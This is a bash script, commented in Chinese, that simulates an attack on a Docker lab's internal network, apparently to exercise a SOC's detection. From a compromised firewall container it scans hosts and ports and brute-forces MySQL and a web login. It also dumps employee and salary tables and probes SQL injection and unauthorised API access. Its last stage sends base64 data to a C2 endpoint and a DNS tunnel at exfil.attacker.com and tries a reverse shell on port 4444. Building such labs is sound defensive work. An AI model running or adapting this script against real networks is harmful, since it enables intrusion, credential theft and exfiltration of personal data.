#!/bin/bash
# ============================================================
# 内网攻击模拟脚本
# 假设 Web 服务器已被攻占，从 DMZ/已控主机对内网发起攻击
# 横向移动攻击通过 int-fw 执行(模拟穿透防火墙)
# ============================================================
set -e

ATTACK_LOG="/tmp/attack-internal-$(date +%Y%m%d-%H%M%S).log"
exec > >(tee "$ATTACK_LOG") 2>&1

echo "=========================================="
echo "内网攻击模拟 - $(date)"
echo "=========================================="

# ---------- 1. Office 网段主机发现 ----------
echo ""
echo "========== [1] Office 网段扫描 (10.30.0.0/24) =========="

docker exec int-fw sh -c '
echo "--- 主机发现 ---"
for ip in 10.30.0.5 10.30.0.10 10.30.0.20 10.30.0.21 10.30.0.22; do
  ping -c 1 -W 1 $ip > /dev/null 2>&1 && echo "  [UP] $ip" || echo "  [DOWN] $ip"
done

echo ""
echo "--- 端口扫描 10.30.0.20 (MySQL) ---"
for port in 22 80 443 3306 5000 8080 6379 27017; do
  timeout 2 bash -c "echo > /dev/tcp/10.30.0.20/$port" 2>/dev/null && echo "  [OPEN] 10.30.0.20:$port" || true
done

echo ""
echo "--- 端口扫描 10.30.0.10 (OA) ---"
for port in 22 80 443 3306 5000 8080 3000 9090; do
  timeout 2 bash -c "echo > /dev/tcp/10.30.0.10/$port" 2>/dev/null && echo "  [OPEN] 10.30.0.10:$port" || true
done
' 2>&1

# ---------- 2. MySQL 暴力破解与数据窃取 ----------
echo ""
echo "========== [2] MySQL 攻击 (10.30.0.20:3306) =========="

docker exec int-fw sh -c '
echo "--- MySQL 暴力破解 ---"
CREDS="root:root_password root:password dvwa:dvwa_password oa_user:oa_password admin:admin"
for cred in $CREDS; do
  user=$(echo $cred | cut -d: -f1)
  pass=$(echo $cred | cut -d: -f2)
  if mysql -h 10.30.0.20 -u "$user" -p"$pass" -e "SELECT 1" 2>/dev/null | grep -q 1; then
    echo "  [SUCCESS] $user / $pass"
  fi
done

echo ""
echo "--- 数据窃取 (oa_user) ---"
mysql -h 10.30.0.20 -u oa_user -poa_password oa -e "
  SELECT COUNT(*) AS emp_count FROM employees;
  SELECT * FROM employees LIMIT 15;
  SELECT COUNT(*) AS salary_count FROM salary;
  SELECT * FROM salary LIMIT 10;
  SELECT COUNT(*) AS finance_count FROM finance_records;
" 2>/dev/null

echo ""
echo "--- 数据库结构侦察 ---"
mysql -h 10.30.0.20 -u oa_user -poa_password -e "
  SELECT table_schema, table_name FROM information_schema.tables
  WHERE table_schema NOT IN ('\''mysql'\'', '\''information_schema'\'', '\''performance_schema'\'');
  SELECT user, host FROM mysql.user;
" 2>/dev/null

echo ""
echo "--- 大量数据导出 (触发数据外传检测) ---"
mysql -h 10.30.0.20 -u oa_user -poa_password oa -e "
  SELECT e.name, e.department, s.amount
  FROM employees e JOIN salary s ON e.id = s.employee_id
  WHERE s.amount > 5000
  ORDER BY s.amount DESC;
" 2>/dev/null | wc -l
echo "  rows exported"

echo ""
echo "--- SELECT * 全表扫描 ---"
mysql -h 10.30.0.20 -u oa_user -poa_password oa -e "SELECT * FROM employees;" 2>/dev/null | wc -l
echo "  employees rows"
mysql -h 10.30.0.20 -u oa_user -poa_password oa -e "SELECT * FROM salary;" 2>/dev/null | wc -l
echo "  salary rows"
' 2>&1

# ---------- 3. OA 系统攻击 ----------
echo ""
echo "========== [3] OA 系统攻击 (10.30.0.10:5000) =========="

docker exec int-fw sh -c '
echo "--- 信息收集: 接口探测 ---"
for path in /health /api/login /api/employees /api/employees/search /api/salary /api/finance /api/export /api/admin /api/users; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" --max-time 3 "http://10.30.0.10:5000$path")
  echo "  $path => HTTP $CODE"
done

echo ""
echo "--- 登录暴力破解 ---"
for user in admin oa_user root test; do
  for pass in admin oa_password 123456 password admin123; do
    RESULT=$(curl -s -X POST http://10.30.0.10:5000/api/login \
      -H "Content-Type: application/json" \
      -d "{\"username\":\"$user\",\"password\":\"$pass\"}" --max-time 3 2>/dev/null)
    if echo "$RESULT" | grep -qi "success\|token\|login"; then
      echo "  [LIKELY SUCCESS] $user / $pass"
    fi
  done
done

echo ""
echo "--- SQL 注入探测 ---"
for payload in "test'\'' OR '\''1'\''='\''1" "test'\'' UNION SELECT NULL,NULL,NULL--"; do
  SIZE=$(curl -s "http://10.30.0.10:5000/api/employees/search?keyword=$payload" --max-time 3 2>/dev/null | wc -c)
  echo "  payload=[$payload] response=$SIZE bytes"
done

echo ""
echo "--- 越权访问 ---"
curl -s "http://10.30.0.10:5000/api/salary" --max-time 3 2>/dev/null | head -200
echo ""
curl -s "http://10.30.0.10:5000/api/finance" --max-time 3 2>/dev/null | head -200

echo ""
echo "--- 大量数据导出 ---"
curl -s "http://10.30.0.10:5000/api/employees?limit=100000" --max-time 10 2>/dev/null | wc -c
echo "  bytes exported from employees endpoint"
curl -s -X POST "http://10.30.0.10:5000/api/export" -H "Content-Type: application/json" \
  -d "{\"table\":\"employees\",\"format\":\"csv\"}" --max-time 10 2>/dev/null | wc -c
echo "  bytes exported from csv export"
' 2>&1

# ---------- 4. SOC 方向探测 ----------
echo ""
echo "========== [4] SOC 探测 (10.40.0.0/24) =========="

docker exec int-fw sh -c '
echo "--- SOC 网段扫描 ---"
for ip in 10.40.0.10 10.40.0.11 10.40.0.12 10.40.0.13; do
  ping -c 1 -W 1 $ip > /dev/null 2>&1 && echo "  [UP] $ip" || echo "  [DOWN] $ip"
done

echo ""
echo "--- SOC 端口探测 ---"
for ip in 10.40.0.10 10.40.0.11 10.40.0.12 10.40.0.13; do
  for port in 9200 9600 5601 55000 1514; do
    timeout 2 bash -c "echo > /dev/tcp/$ip/$port" 2>/dev/null && echo "  [OPEN] $ip:$port" || true
  done
done
' 2>&1

# ---------- 5. 数据外传 ----------
echo ""
echo "========== [5] 数据外传 =========="

docker exec int-fw sh -c '
echo "--- 尝试向外部发送窃取数据 ---"
DATA=$(mysql -h 10.30.0.20 -u oa_user -poa_password oa -e "SELECT name, email, department FROM employees LIMIT 10" 2>/dev/null | base64 -w0 2>/dev/null | head -c 500)

echo "  [*] 通过 HTTP 外传..."
curl -s -o /dev/null -w "  POST to C2: HTTP %{http_code}\n" --max-time 5 \
  -X POST http://10.10.0.10:9999/exfil -d "$DATA" 2>/dev/null || echo "  [BLOCKED] HTTP exfil blocked"

echo "  [*] 通过 DNS 隧道..."
dig +short "$(echo $DATA | head -c 30 | base64 -w0 2>/dev/null).exfil.attacker.com" 2>/dev/null || echo "  [BLOCKED] DNS tunnel blocked"

echo ""
echo "--- 尝试打开反向 Shell ---"
timeout 3 bash -c "echo > /dev/tcp/10.10.0.10/4444" 2>/dev/null && echo "  [OPEN] Reverse shell to 10.10.0.10:4444" || echo "  [BLOCKED] Reverse shell blocked"
' 2>&1

echo ""
echo "=========================================="
echo "内网攻击模拟完成 - $(date)"
echo "=========================================="
